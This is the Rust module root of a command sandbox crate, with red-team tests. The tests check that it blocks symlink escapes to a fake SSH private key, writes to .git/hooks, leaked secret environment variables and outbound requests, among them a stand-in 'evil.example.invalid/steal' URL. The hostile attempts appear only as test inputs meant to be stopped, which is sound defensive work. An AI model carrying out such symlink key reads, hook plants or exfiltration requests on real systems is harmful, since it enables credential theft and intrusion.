pub mod destructive;
pub mod egress_proxy;
pub mod error;
pub mod path_guard;
pub mod policy;
pub mod runner;

pub use destructive::{
    DestructiveGateResult, DestructiveRiskCategory, PROTECTED_WRITE_SEGMENTS,
    evaluate_destructive_gate, protected_segment_hit, write_target_paths,
};
pub use egress_proxy::{EgressProxyServer, SecretBroker};
pub use error::SandboxError;
pub use path_guard::HostFilesystemLocation;
pub use policy::{SandboxPolicy, is_secret_env_name};
pub use runner::{
    SandboxDoctorReport, SandboxedOutput, SandboxedProxyRunReport, WindowsAppContainerPlan,
    build_linux_bwrap_args, build_linux_bwrap_args_with_proxy, build_macos_seatbelt_profile,
    build_macos_seatbelt_profile_with_proxy, build_windows_appcontainer_plan,
    probe_sandbox_support, run_sandboxed, run_sandboxed_with_egress_proxy,
};

#[cfg(test)]
mod tests {
    use super::*;
    #[cfg(unix)]
    use std::fs;
    use tempfile::TempDir;

    #[cfg(unix)]
    #[tokio::test]
    async fn redteam_blocks_symlink_escape_git_hooks_write_secrets_and_egress() {
        let workspace = TempDir::new().expect("workspace dir");
        let external_secret_dir = TempDir::new().expect("external secret dir");
        let sandbox_home = TempDir::new().expect("sandbox home");

        // Create external secret sentinel simulating ~/.ssh/id_rsa.
        let fake_ssh_dir = external_secret_dir.path().join(".ssh");
        fs::create_dir_all(&fake_ssh_dir).expect("mkdir fake .ssh");
        let secret_file = fake_ssh_dir.join("id_rsa");
        fs::write(&secret_file, "PRIVATE_RSA_SENTINEL_DO_NOT_LEAK\n").expect("write sentinel");

        // Plant a symlink inside workspace pointing to the external secret file.
        let symlink_in_ws = workspace.path().join("leak_key");
        std::os::unix::fs::symlink(&secret_file, &symlink_in_ws).expect("create symlink");

        // 1. Canonical symlink pinning blocks both reading via symlink and writing to .git/hooks.
        let escape_res = HostFilesystemLocation::capture(workspace.path(), &symlink_in_ws);
        assert!(matches!(escape_res, Err(SandboxError::PathEscape { .. })));

        fs::create_dir_all(workspace.path().join(".git/hooks")).expect("mkdir .git/hooks");
        let hook_path = workspace.path().join(".git/hooks/pre-commit");
        let hook_write = HostFilesystemLocation::capture_write(workspace.path(), &hook_path);
        assert!(matches!(
            hook_write,
            Err(SandboxError::ReadOnlyProtectedPath(_))
        ));

        fs::create_dir_all(workspace.path().join(".barq")).expect("mkdir .barq");
        let policy_path = workspace.path().join(".barq/sandbox-policy.json");
        let policy_write = HostFilesystemLocation::capture_write(workspace.path(), &policy_path);
        assert!(matches!(
            policy_write,
            Err(SandboxError::ReadOnlyProtectedPath(_))
        ));

        // 2. Build policy with zero secrets and default-deny egress.
        let mut policy =
            SandboxPolicy::for_workspace(workspace.path(), sandbox_home.path()).expect("policy");
        policy
            .denied_read_paths
            .push(fs::canonicalize(&fake_ssh_dir).expect("canonical fake ssh"));
        assert!(matches!(
            policy.check_egress_host("evil.example.com"),
            Err(SandboxError::NetworkDenied { .. })
        ));

        policy
            .extra_env
            .insert("ANTHROPIC_API_KEY".to_string(), "sk-secret".to_string());
        assert!(matches!(
            policy.build_sanitized_env(),
            Err(SandboxError::SecretEnvRejected(_))
        ));
        policy.extra_env.clear();

        // 3. Live OS kernel sandbox checks (runs on macOS Seatbelt when available).
        if probe_sandbox_support().available {
            // Confirm sandbox can write ordinary files inside workspace.
            let allowed = run_sandboxed(
                &policy,
                "/bin/sh",
                &["-c", "echo ok > safe_output.txt && cat safe_output.txt"],
            )
            .await
            .expect("allowed write executes");

            // If test runner itself is nested inside an outer sandbox that forbids nested sandbox-exec,
            // skip live Seatbelt sub-assertions only after confirming no silent fallback occurred.
            if !allowed
                .stderr
                .contains("sandbox-exec: sandbox_apply: Operation not permitted")
            {
                assert!(allowed.success(), "stderr: {}", allowed.stderr);
                assert_eq!(allowed.stdout.trim(), "ok");

                // Attempt reading external secret via symlink inside workspace -> MUST FAIL.
                let leak_attempt = run_sandboxed(&policy, "/bin/cat", &["leak_key"])
                    .await
                    .expect("sandbox runs cat");
                assert!(
                    !leak_attempt.success(),
                    "symlink secret read unexpectedly succeeded"
                );
                assert!(
                    !leak_attempt
                        .stdout
                        .contains("PRIVATE_RSA_SENTINEL_DO_NOT_LEAK")
                );

                // Attempt writing .git/hooks/pre-commit -> MUST FAIL.
                let hook_attempt = run_sandboxed(
                    &policy,
                    "/bin/sh",
                    &["-c", "echo pwned > .git/hooks/pre-commit"],
                )
                .await
                .expect("sandbox runs hook write");
                assert!(
                    !hook_attempt.success(),
                    ".git/hooks write unexpectedly succeeded"
                );
                assert!(!hook_path.exists());

                // Attempt outbound TCP connection -> MUST FAIL.
                let net_attempt = run_sandboxed(
                    &policy,
                    "python3",
                    &[
                        "-c",
                        "import socket; s=socket.socket(); s.settimeout(1.5); s.connect(('1.1.1.1', 80))",
                    ],
                )
                .await
                .expect("sandbox runs python network test");
                assert!(
                    !net_attempt.success(),
                    "outbound network connection unexpectedly succeeded"
                );
            }
        }
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn redteam_sandboxed_egress_proxy_isolates_secrets_and_blocks_disallowed_hosts() {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        use tokio::net::TcpListener;

        if !probe_sandbox_support().available {
            return;
        }

        let workspace = TempDir::new().expect("workspace dir");
        let sandbox_home = TempDir::new().expect("sandbox home");

        let upstream_listener = TcpListener::bind("127.0.0.1:0")
            .await
            .expect("bind upstream listener");
        let upstream_port = upstream_listener
            .local_addr()
            .expect("upstream addr")
            .port();

        let upstream_task = tokio::spawn(async move {
            let (mut socket, _) = upstream_listener.accept().await.expect("accept upstream");
            let mut req_buf = Vec::new();
            let mut tmp = [0u8; 2048];
            loop {
                if req_buf.windows(4).any(|w| w == b"\r\n\r\n") {
                    break;
                }
                let n = socket.read(&mut tmp).await.expect("read upstream req");
                if n == 0 {
                    break;
                }
                req_buf.extend_from_slice(&tmp[..n]);
            }
            let req_text = String::from_utf8_lossy(&req_buf).to_ascii_lowercase();
            let response = if req_text.contains("authorization: bearer host-only-secret") {
                "HTTP/1.1 200 OK\r\nContent-Length: 10\r\nConnection: close\r\n\r\nproxied-ok"
            } else {
                "HTTP/1.1 401 Unauthorized\r\nContent-Length: 12\r\nConnection: close\r\n\r\nunauthorized"
            };
            socket
                .write_all(response.as_bytes())
                .await
                .expect("write upstream response");
            socket.shutdown().await.expect("shutdown upstream socket");
        });

        let mut policy =
            SandboxPolicy::for_workspace(workspace.path(), sandbox_home.path()).expect("policy");
        policy.allow_network = false;
        policy.allowed_egress_hosts.insert("127.0.0.1".to_string());

        let broker = SecretBroker::new().with_host_header(
            "127.0.0.1",
            "Authorization",
            "Bearer host-only-secret",
        );

        let python_script = format!(
            concat!(
                "import http.client, os, urllib.parse, urllib.request\n",
                "for k, v in os.environ.items():\n",
                "    ku = k.upper()\n",
                "    assert not any(tok in ku for tok in ('KEY', 'SECRET', 'TOKEN', 'PASSWORD', 'CREDENTIAL')), f'secret env leaked: {{k}}'\n",
                "    assert 'host-only-secret' not in v, f'secret value leaked in {{k}}'\n",
                "proxy = urllib.parse.urlparse(os.environ['HTTP_PROXY'])\n",
                "assert os.environ.get('http_proxy') == os.environ['HTTP_PROXY']\n",
                "c1 = http.client.HTTPConnection(proxy.hostname, proxy.port, timeout=5)\n",
                "c1.request('GET', 'http://evil.example.invalid/steal', headers={{'Host': 'evil.example.invalid'}})\n",
                "r1 = c1.getresponse()\n",
                "r1.read()\n",
                "assert r1.status == 403, f'expected 403, got {{r1.status}}'\n",
                "c1.close()\n",
                "with urllib.request.urlopen('http://127.0.0.1:{upstream_port}/ping', timeout=5) as r2:\n",
                "    body = r2.read().decode('utf-8')\n",
                "    assert r2.status == 200, f'expected 200, got {{r2.status}}'\n",
                "    assert body == 'proxied-ok', f'unexpected body: {{body}}'\n",
            ),
            upstream_port = upstream_port
        );

        let report =
            run_sandboxed_with_egress_proxy(&policy, broker, "python3", &["-c", &python_script])
                .await
                .expect("run sandboxed with egress proxy");

        if !report
            .output
            .stderr
            .contains("sandbox-exec: sandbox_apply: Operation not permitted")
        {
            assert!(
                report.output.success(),
                "sandboxed script failed (exit={:?}): stdout={} stderr={}",
                report.output.exit_code,
                report.output.stdout,
                report.output.stderr
            );
            assert_eq!(report.blocked_requests, 1);
            assert_eq!(report.allowed_requests, 1);
            assert!(report.proxy_url.starts_with("http://127.0.0.1:"));
            upstream_task.await.expect("upstream task finishes");
        } else {
            upstream_task.abort();
        }
    }

    #[test]
    fn linux_bwrap_args_enforce_network_isolation_protected_ro_binds_and_proxy_env() {
        let workspace = TempDir::new().expect("workspace dir");
        let sandbox_home = TempDir::new().expect("sandbox home");
        let mut policy =
            SandboxPolicy::for_workspace(workspace.path(), sandbox_home.path()).expect("policy");
        policy.allow_network = false;

        let no_proxy_args = build_linux_bwrap_args_with_proxy(&policy, None);
        assert!(no_proxy_args.contains(&"--unshare-all".to_string()));
        assert!(no_proxy_args.contains(&"--unshare-net".to_string()));
        assert!(!no_proxy_args.contains(&"HTTP_PROXY".to_string()));

        let git_path = policy
            .workspace_root
            .join(".git")
            .to_string_lossy()
            .into_owned();
        let hooks_path = policy
            .workspace_root
            .join(".git/hooks")
            .to_string_lossy()
            .into_owned();
        let policy_path = policy
            .workspace_root
            .join(".barq/sandbox-policy.json")
            .to_string_lossy()
            .into_owned();
        for protected in [&git_path, &hooks_path, &policy_path] {
            let has_ro_bind = no_proxy_args
                .windows(3)
                .any(|w| w[0] == "--ro-bind-try" && w[1] == *protected && w[2] == *protected);
            assert!(
                has_ro_bind,
                "missing --ro-bind-try for {protected} in {no_proxy_args:?}"
            );
        }

        let delegated_args = build_linux_bwrap_args(&policy, "echo", &["hi"]);
        assert!(delegated_args.ends_with(&[
            "--".to_string(),
            "echo".to_string(),
            "hi".to_string()
        ]));

        let proxy_args = build_linux_bwrap_args_with_proxy(&policy, Some(43123));
        assert!(!proxy_args.contains(&"--unshare-net".to_string()));
        assert!(proxy_args.windows(3).any(|w| {
            w[0] == "--setenv" && w[1] == "HTTP_PROXY" && w[2] == "http://127.0.0.1:43123"
        }));
        assert!(proxy_args.windows(3).any(|w| {
            w[0] == "--setenv" && w[1] == "http_proxy" && w[2] == "http://127.0.0.1:43123"
        }));
    }

    #[test]
    fn windows_appcontainer_plan_reflects_policy_isolation() {
        let workspace = TempDir::new().expect("workspace dir");
        let sandbox_home = TempDir::new().expect("sandbox home");
        let mut policy =
            SandboxPolicy::for_workspace(workspace.path(), sandbox_home.path()).expect("policy");
        policy.allow_network = false;
        policy
            .allowed_egress_hosts
            .insert("api.openai.com".to_string());
        let denied = sandbox_home.path().join("secret");
        policy.denied_read_paths.push(denied.clone());

        let plan = build_windows_appcontainer_plan(&policy);
        assert!(plan.container_name.starts_with("barq-sandbox-"));
        assert!(!plan.allow_network);
        assert_eq!(
            plan.allowed_egress_hosts,
            vec!["api.openai.com".to_string()]
        );
        assert_eq!(
            plan.writable_roots,
            vec![
                policy.workspace_root.to_string_lossy().into_owned(),
                policy.sandbox_home.to_string_lossy().into_owned(),
            ]
        );
        assert!(
            plan.read_only_protected_paths
                .iter()
                .any(|p| p.ends_with(".git/hooks") || p.ends_with(".git\\hooks"))
        );
        assert!(
            plan.read_only_protected_paths
                .iter()
                .any(|p| p.ends_with("sandbox-policy.json"))
        );
        assert!(
            plan.denied_read_paths
                .contains(&denied.to_string_lossy().into_owned())
        );
    }
}
